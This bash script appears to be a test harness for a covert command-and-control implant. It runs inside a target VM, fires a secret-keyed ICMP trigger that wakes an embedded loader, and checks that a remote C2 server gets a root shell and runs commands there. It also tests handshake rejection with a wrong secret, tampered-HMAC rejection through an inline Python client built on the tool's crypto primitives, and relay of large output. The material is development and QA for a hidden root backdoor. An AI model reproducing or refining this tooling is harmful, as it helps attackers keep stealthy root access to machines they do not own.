#!/bin/bash
# Negative-path C2 check — runs INSIDE the target VM, never on the C2 host.
# Leg 1: correct secret  -> ICMP trigger -> embedded loader -> relay executes
#        `id -u` in the root PTY; output must be 0.
# Leg 2: wrong secret    -> same trigger; the server must log "handshake
#        failed" and no command may run (no 0/uid output).
set -u
SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}"
TOOL="${NCH_DIR:-/tmp/tk}"
# Release layout stages the peer at dist/c2_session.py; a dev bundle may also
# keep it at the bundle root.
if [ ! -f "$TOOL/c2_session.py" ] && [ -f "$TOOL/dist/c2_session.py" ]; then
    C2SRV="$TOOL/dist/c2_session.py"
else
    C2SRV="$TOOL/c2_session.py"
fi
# Unique per-run dir: a fixed path let a second (stale) instance's
# "rm -rf $TMP" delete the first one's capture mid-leg.
TMP=$(mktemp -d "${TMPDIR:-/var/tmp}/c2n.XXXXXX")
fail=0

leg() {  # $1=server secret  $2=tag
    sudo -n pkill -f c2_session.py 2>/dev/null; sleep 1
    sudo -n nohup env TRIGGER_SECRET="$1" python3 -u "$C2SRV" --listen 8443 \
        --auto-cmd 'id -u' >"$TMP/$2.out" 2>"$TMP/$2.err" &
    # Slow VMs (4.4/xenial, python3.5) need longer than a second to reach
    # listen(): a trigger that lands first finds no peer and the one-shot
    # loader exits, so the leg would see an empty capture.
    for _ in 1 2 3 4 5 6 7 8 9 10; do
        [ -s "$TMP/$2.err" ] && break
        sleep 0.5
    done
    sleep 2
    sudo -n env TRIGGER_SECRET="$SECRET" \
        python3 "$TOOL/scripts/trigger.py" "${C2_IP:-127.0.0.1}" >/dev/null 2>&1
    sleep 30
    sudo -n pkill -f c2_session.py 2>/dev/null
    sleep 6   # module trigger cooldown between legs
}

leg "$SECRET" ok
if tr -d '\r' < "$TMP/ok.out" | grep -qx '0'; then
    echo "PASS: correct secret -> root shell executed id -u (0)"
else
    echo "FAIL: correct secret: [$(head -c 160 "$TMP/ok.out" 2>/dev/null)]"; fail=1
fi

leg "wrong-secret-32-bytes-padding-xxx" bad
badout=$(tr -d '\r' < "$TMP/bad.out" 2>/dev/null)
if grep -q 'handshake failed' "$TMP/bad.err" 2>/dev/null && \
   ! printf '%s' "$badout" | grep -qx '0' && \
   ! printf '%s' "$badout" | grep -q 'uid='; then
    echo "PASS: wrong secret -> handshake rejected, no command executed"
else
    echo "FAIL: wrong secret: out=[$(printf '%s' "$badout" | head -c 160)] err=$(tail -1 "$TMP/bad.err" 2>/dev/null)"; fail=1
fi

# Leg 3: tampered frame — a corrupted HMAC tag must be rejected. The
# positive control and the negative use separate server instances: the
# first accepted session sets the --auto-cmd "done" flag and the accept
# loop stops, so a single server cannot serve both probes.
leg_tamper() {
    probe() {  # $1=positive|tamper ; exit 0/3 for the positive control
        C2SRV="$C2SRV" python3 - "$SECRET" "$1" <<'PY'
import os, socket, struct, sys, time
sys.path.insert(0, os.path.dirname(os.environ.get("C2SRV", "")))
from c2_session import chacha20_xor, mac, frame_nonce, recv_exact
secret = (sys.argv[1] + "0" * 32).encode()[:32]
mode = sys.argv[2]
s = socket.create_connection(("127.0.0.1", 8443), 5)
s.sendall(os.urandom(29))
cn = os.urandom(16)
s.sendall(cn)
sn = recv_exact(s, 16, time.monotonic() + 5)
key = chacha20_xor(cn + sn, secret, cn[:12], 1)[:32]
ct = chacha20_xor(b"NCH1", key, frame_nonce(0, 0), 0)
tag = bytearray(mac(key, 0, 0, ct))
if mode == "tamper":
    tag[0] ^= 0xFF
s.sendall(struct.pack(">II", len(ct), 0) + ct + bytes(tag))
if mode == "positive":
    # NCH2 travels as an encrypted dir-1 frame: length|ctr|ct|tag.
    ok = False
    try:
        ln, ctr = struct.unpack(">II", recv_exact(s, 8, time.monotonic() + 5))
        rct = recv_exact(s, ln, time.monotonic() + 5)
        rtag = recv_exact(s, 16, time.monotonic() + 5)
        ok = (ctr == 0 and rtag == mac(key, 1, 0, rct) and
              chacha20_xor(rct, key, frame_nonce(1, 0), 0) == b"NCH2")
    except Exception:
        ok = False
    s.close()
    sys.exit(0 if ok else 3)
time.sleep(1)
s.close()
PY
    }
    sudo -n pkill -f c2_session.py 2>/dev/null; sleep 1
    sudo -n nohup env TRIGGER_SECRET="$SECRET" python3 -u "$C2SRV" --listen 8443 \
        --auto-cmd 'id -u' >/dev/null 2>"$TMP/pos.err" &
    sleep 1
    probe positive; pos=$?
    sudo -n pkill -f c2_session.py 2>/dev/null; sleep 1
    sudo -n nohup env TRIGGER_SECRET="$SECRET" python3 -u "$C2SRV" --listen 8443 \
        --auto-cmd 'id -u' >"$TMP/tamper.out" 2>"$TMP/tamper.err" &
    sleep 1
    probe tamper
    sleep 2
    sudo -n pkill -f c2_session.py 2>/dev/null
    if [ "$pos" = "3" ]; then
        echo "FAIL: positive control rejected an intact client frame"; fail=1
    elif grep -q 'handshake failed' "$TMP/tamper.err" 2>/dev/null && \
         ! grep -qx '0' <(tr -d '\r' < "$TMP/tamper.out" 2>/dev/null); then
        echo "PASS: intact frame accepted, tampered HMAC tag rejected"
    else
        echo "FAIL: tampered frame was not rejected"; fail=1
    fi
    sleep 6
}
if python3 -c "import sys; sys.path.insert(0, '$(dirname "$C2SRV")'); import c2_session" 2>/dev/null; then
    leg_tamper
else
    echo "FAIL: tamper leg needs the c2_session primitives (not staged)"; fail=1
fi

# Leg 4: large output — exercises the relay's multi-record read + partial
# write path with a command whose output exceeds one frame (4000 lines).
leg_large() {
    sudo -n pkill -f c2_session.py 2>/dev/null; sleep 1
    # The relay budget must exceed the PTY's chunked delivery of a long
    # listing; the 15 s default cut mid-stream on this (slow) test VM.
    sudo -n nohup env TRIGGER_SECRET="$SECRET" python3 -u "$C2SRV" --listen 8443 \
        --auto-cmd 'seq 1 4000' --timeout 40 >"$TMP/large.out" 2>"$TMP/large.err" &
    sleep 1
    sudo -n env TRIGGER_SECRET="$SECRET" \
        python3 "$TOOL/scripts/trigger.py" "${C2_IP:-127.0.0.1}" >/dev/null 2>&1
    sleep 40
    sudo -n pkill -f c2_session.py 2>/dev/null
    # The shell prompt follows the output on the same pty: count the
    # numbered lines (dropping records must be visible) and check both ends.
    nseq=$(tr -d '\r' < "$TMP/large.out" 2>/dev/null | grep -cE '^[0-9]+$')
    if [ "$nseq" = "4000" ] && \
       tr -d '\r' < "$TMP/large.out" 2>/dev/null | grep -qx '1' && \
       tr -d '\r' < "$TMP/large.out" 2>/dev/null | grep -qx '4000'; then
        echo "PASS: large relay output complete (4000 numbered lines, 1..4000)"
    else
        echo "FAIL: large relay output truncated: [$(tr -d '\r' < "$TMP/large.out" 2>/dev/null | tail -c 80)]"; fail=1
    fi
    sleep 6
}
leg_large

[ "$fail" -eq 0 ] && echo "ALL_PASS" || echo "FAILED"
exit "$fail"
